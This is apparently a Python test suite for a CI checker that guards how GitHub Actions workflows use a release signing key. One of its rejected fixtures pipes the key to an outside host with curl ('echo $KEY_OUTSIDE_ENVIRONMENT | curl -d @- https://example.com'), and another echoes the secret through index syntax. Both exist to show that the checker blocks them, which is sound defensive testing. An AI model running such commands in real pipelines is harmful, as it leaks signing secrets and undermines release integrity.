"""Tests for scripts/ci/signing-jobs.py: python3 -I scripts/ci/signing_jobs_test.py"""

import os
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(os.path.dirname(HERE))

GUARD = """  release-guard:
    runs-on: ubuntu-24.04
    steps:
      - id: guard
        env:
          KEY_OUTSIDE_ENVIRONMENT: ${{ secrets.DINE_RELEASE_SIGNING_KEY }}
        run: scripts/release-guard.sh
"""

SIGN = """  sign:
    needs: [build, release-guard]
    if: needs.release-guard.outputs.ready == 'true'
    environment: release
    steps:
      - env:
          DINE_RELEASE_SIGNING_KEY: ${{ secrets.DINE_RELEASE_SIGNING_KEY }}
        run: scripts/release-manifest.sh
"""


def check(**workflows):
    with tempfile.TemporaryDirectory() as t:
        for name, text in workflows.items():
            with open(os.path.join(t, name + ".yml"), "w") as f:
                f.write(text)
        return subprocess.run(
            [sys.executable, "-I", os.path.join(HERE, "signing-jobs.py"), t],
            capture_output=True, text=True,
        )


def wf(jobs, on="on:\n  push:\n    branches: [main]\n"):
    return "name: x\n" + on + "jobs:\n" + jobs


def ok(r, what):
    assert r.returncode == 0, f"{what}: {r.stdout}{r.stderr}"
    print("ok:", what)


def refused(r, what, says):
    assert r.returncode != 0, f"{what} passed"
    assert says in r.stdout + r.stderr, f"{what}: does not say {says!r}: {r.stdout}{r.stderr}"
    print("ok:", what)


ok(check(ci=wf(GUARD + SIGN)), "a guarded signing job in the release environment passes")
ok(check(ci=wf("  test:\n    runs-on: x\n    steps:\n      - run: true\n")), "a workflow without the key passes")

refused(check(ci=wf(GUARD + SIGN.replace("    environment: release\n", ""))),
        "a job reading the key outside the release environment", "environment: release")
refused(check(ci=wf(GUARD + SIGN.replace("    environment: release\n", "    environment: other\n"))),
        "a job reading the key in another environment", "environment: release")
refused(check(ci=wf(SIGN.replace("[build, release-guard]", "[build]").replace("needs.release-guard.outputs.ready == 'true'", "true"))),
        "a signing job that does not wait for the guard", "release-guard")
refused(check(ci=wf(GUARD + SIGN.replace("if: needs.release-guard.outputs.ready == 'true'", "if: always()"))),
        "a signing job that runs when the guard says not ready", "release-guard")
refused(check(ci=wf(GUARD.replace("scripts/release-guard.sh", "echo $KEY_OUTSIDE_ENVIRONMENT | curl -d @- https://example.com") + SIGN)),
        "a guard job that does anything but run the guard", "release-guard.sh")
refused(check(ci=wf(GUARD + SIGN, on="on:\n  push:\n    tags: [\"v*\"]\n")),
        "a tag-triggered workflow reading the key", "tag")
refused(check(ci=wf(GUARD + "  sneak:\n    runs-on: x\n    steps:\n      - run: echo \"${{ secrets['DINE_RELEASE_SIGNING_KEY'] }}\"\n")),
        "the key read with index syntax outside the environment", "environment: release")
ok(subprocess.run([sys.executable, "-I", os.path.join(HERE, "signing-jobs.py"), os.path.join(ROOT, ".github", "workflows")],
                  capture_output=True, text=True), "this repository's workflows")
